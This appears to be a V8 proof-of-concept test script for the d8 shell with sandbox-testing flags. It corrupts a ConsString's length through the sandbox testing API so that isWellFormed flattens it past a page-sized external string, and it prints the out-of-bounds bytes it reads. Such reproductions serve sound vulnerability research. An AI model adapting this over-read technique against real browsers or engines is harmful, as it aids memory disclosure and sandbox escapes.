// Isolated, test-API-only diagnostic for the StringSlowFlatten leaf copy.
// Requires --use-external-strings so d8's read() produces an
// ExternalOneByteString whose payload lives outside the main sandbox.
// Flags: --sandbox-testing --allow-natives-syntax --use-external-strings
if (typeof Sandbox !== 'object' ||
    typeof Sandbox.corruptObjectField !== 'function') {
  throw new Error('requires sandbox memory-corruption API');
}

// Both payloads are exactly one OS page (4096 bytes), so
// ExternalStringsCage::AllocateRaw() derives redzone_size == 0 and does NOT
// poison anything behind the string. A read past the end therefore continues
// into the neighbouring page instead of aborting on an ASan redzone.
const A = read('pocs/ext-pad-a-748179793.txt');
const B = read('pocs/ext-pad-b-748179793.txt');
print('A.len=' + A.length + ' A.addr=' + Sandbox.getAddressOf(A));
print('B.len=' + B.length + ' B.addr=' + Sandbox.getAddressOf(B));
%DebugPrint(A);

const root = '\u0800' + A;   // two-byte ConsString: avoids isWellFormed's
                             // one-byte fast path so Flatten() runs.
const EXACT = 4096;
const OVER = 64;
Sandbox.corruptObjectField(root, 'length', 1 + EXACT + OVER);
print('CORRUPTED root.length=' + (1 + EXACT + OVER));

const r = String.prototype.isWellFormed.call(root);
print('RETURNED ' + r + ' root.length=' + root.length);

let out = [];
for (let i = EXACT - 8; i < EXACT + OVER; i++) {
  out.push(root.charCodeAt(i));
}
print('TAIL=' + out.join(','));

let txt = '';
for (let i = EXACT; i < EXACT + 12; i++) {
  txt += String.fromCharCode(root.charCodeAt(i) & 0xff);
}
print('LEAK_HEAD=' + JSON.stringify(txt));
